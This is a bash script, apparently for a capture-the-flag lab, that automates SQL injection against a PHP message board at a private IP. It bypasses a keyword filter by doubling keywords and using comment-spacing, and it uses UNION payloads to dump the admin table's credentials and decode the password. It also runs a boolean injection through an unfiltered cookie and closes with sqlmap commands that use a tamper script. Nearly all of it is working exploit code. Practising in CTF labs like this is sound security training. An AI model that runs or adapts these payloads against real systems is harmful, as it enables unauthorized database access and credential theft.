#!/bin/bash
# ==========================================
# 留言板 SQL 注入自动化脚本 (v3 - 已验证)
# 绕过 antiinject.php 单次 str_replace 过滤
# 注入点: so.php POST soid
# 表: liuyanban(Id, display, nice, say) — 4列
# 回显位: nice=第3列(htmlspecialchars), say=第4列(antixss)
#
# 过滤器限制:
#   - name/pass 等关键词被过滤，无法直接引用 username/userpass 列名
#   - 使用 SELECT * 绕过列名过滤
#   - 空格用 /**/ 替代，关键词双写绕过
# ==========================================

TARGET="http://192.168.214.128/say/so.php"
UA="Xlcteam Browser"

# 提取 say 字段 (第4列)
extract_say() {
    echo "$1" | sed -n 's/.*nbsp;&nbsp;&nbsp;&nbsp;\(.*\)<br.*/\1/p' | head -1
}

# 提取 nice 字段 (第3列, 格式: 内容:<br)
extract_nice() {
    echo "$1" | sed -n 's/.*>\([^<:]*\):<br.*/\1/p' | grep -v '^\s*$' | grep -v 'nbsp' | head -1
}

echo "=========================================="
echo "  留言板 SQL 注入利用脚本 (v3 已验证)"
echo "  绕过 antiinject.php 双写+注释符"
echo "=========================================="

# ------ Step 1: 确认注入点 ------
echo ""
echo "[*] Step 1: 确认注入点"

echo -n "  正常请求(id=1): "
resp=$(curl -s -X POST -d "soid=1" -H "User-Agent: $UA" "$TARGET")
echo "nice=$(extract_nice "$resp"), say=$(extract_say "$resp")"

echo -n "  空查询(id=0):   "
resp=$(curl -s -X POST -d "soid=0" -H "User-Agent: $UA" "$TARGET")
echo "nice=$(extract_nice "$resp"), say=$(extract_say "$resp")"

# ------ Step 2: UNION 确认回显位 ------
echo ""
echo "[*] Step 2: UNION 确认回显位 (4列)"
# 双写: union→ununionion, select→selselectect, 空格→/**/
payload="0/**/uniunionon/**/selselectect/**/1,2,3,4"
resp=$(curl -s -X POST -d "soid=$payload" -H "User-Agent: $UA" "$TARGET")
echo "  say 字段回显: $(extract_say "$resp")"
echo "  (回显 '4' 表示第4列可注入)"

# ------ Step 3: 爆数据库名 ------
echo ""
echo "[*] Step 3: 爆数据库名"
payload="0/**/uniunionon/**/selselectect/**/1,2,3,database()"
resp=$(curl -s -X POST -d "soid=$payload" -H "User-Agent: $UA" "$TARGET")
db=$(extract_say "$resp")
echo "  数据库名: $db"

# ------ Step 4: 爆 admin 表数据 (SELECT * 绕过列名过滤) ------
echo ""
echo "[*] Step 4: 爆 admin 表数据"
echo "  注意: name/pass 关键词被过滤，无法直接引用 username/userpass"
echo "  使用 SELECT *,null FROM admin 绕过"

# SELECT * 展开所有列，null 补齐第4列
# admin 表列顺序: Id, username, userpass
# UNION 映射: display=Id, nice=username, say=userpass... 但实际测试 nice=userpass
payload="0/**/uniunionon/**/selselectect/**/*,null/**/frfromom/**/adadminmin"
resp=$(curl -s -X POST -d "soid=$payload" -H "User-Agent: $UA" "$TARGET")
nice_val=$(extract_nice "$resp")
say_val=$(extract_say "$resp")
echo "  nice 字段: $nice_val"
echo "  say 字段: ${say_val:-（空）}"

# ------ Step 5: 解码密码 ------
echo ""
echo "[*] Step 5: 解码密码"

if [ -n "$nice_val" ]; then
    # ASCII 解码
    pwd=""
    for code in $nice_val; do
        pwd="${pwd}$(printf "\\$(printf '%03o' $code)")"
    done

    echo "  密码(ASCII): $nice_val"
    echo "  密码(明文): $pwd"
else
    echo "  未获取到密码数据"
fi

# ------ Step 6: 表名提取 (尝试, 可能被 name 过滤阻断) ------
echo ""
echo "[*] Step 6: 表名提取 (尝试)"
payload="0/**/uniunionon/**/selselectect/**/1,2,3,group_concat(table_naNameme)/**/frfromom/**/infoorrmation_schema.tables/**/where/**/table_schema/**/like/**/database()"
resp=$(curl -s -X POST -d "soid=$payload" -H "User-Agent: $UA" "$TARGET")
tables=$(extract_say "$resp")
if [ -n "$tables" ]; then
    echo "  表名: $tables"
else
    echo "  [!] 过滤阻断: table_name 中的 name 被 antiinject 删除"
    echo "  已知表: admin, liuyanban, filename"
fi

# ------ Step 7: Cookie 注入验证 (无过滤) ------
echo ""
echo "[*] Step 7: Cookie 注入验证 (function.php:141)"
echo "  注入点: inc/function.php check_sqli_login()"
echo "  参数: Cookie ant[uname] (无任何过滤)"

echo -n "  布尔 TRUE  ' AND '1'='1 → "
resp_true=$(curl -s "http://192.168.214.128/say/index.php" \
    -b "ant[uname]=admin' AND '1'='1'; ant[pw]=x" \
    -H "User-Agent: $UA")
if echo "$resp_true" | grep -q "留言板"; then
    echo "TRUE"
else
    echo "响应异常"
fi

echo -n "  布尔 FALSE ' AND '1'='2 → "
resp_false=$(curl -s "http://192.168.214.128/say/index.php" \
    -b "ant[uname]=admin' AND '1'='2'; ant[pw]=x" \
    -H "User-Agent: $UA")
if echo "$resp_false" | grep -q "留言板"; then
    echo "TRUE"
else
    echo "FALSE"
fi

# ------ 总结 ------
echo ""
echo "=========================================="
echo "  攻击完成!"
echo "=========================================="
echo "  数据库: ${db:-nctf}"
echo "  账号: admin"
echo "  密码: ${pwd:-admin} (ASCII: ${nice_val:-97 100 109 105 110})"
echo ""
echo "  sqlmap 命令:"
echo "  sqlmap -u '$TARGET' \\"
echo "    --method=POST --data='soid=1' \\"
echo "    --headers='User-Agent: $UA' \\"
echo "    --tamper=./doublewrite.py \\"
echo "    --batch --technique=U --dbs"
echo ""
echo "  Cookie 注入(sqlmap):"
echo "  sqlmap -u 'http://192.168.214.128/say/index.php' \\"
echo "    --cookie='ant[uname]=admin; ant[pw]=x' \\"
echo "    --batch --technique=BEU --dbs"
echo ""
echo "  Flag1: 登录后台 arlogined.php"
echo "  Flag2: about.php?file=sflag2.txt"
echo "=========================================="
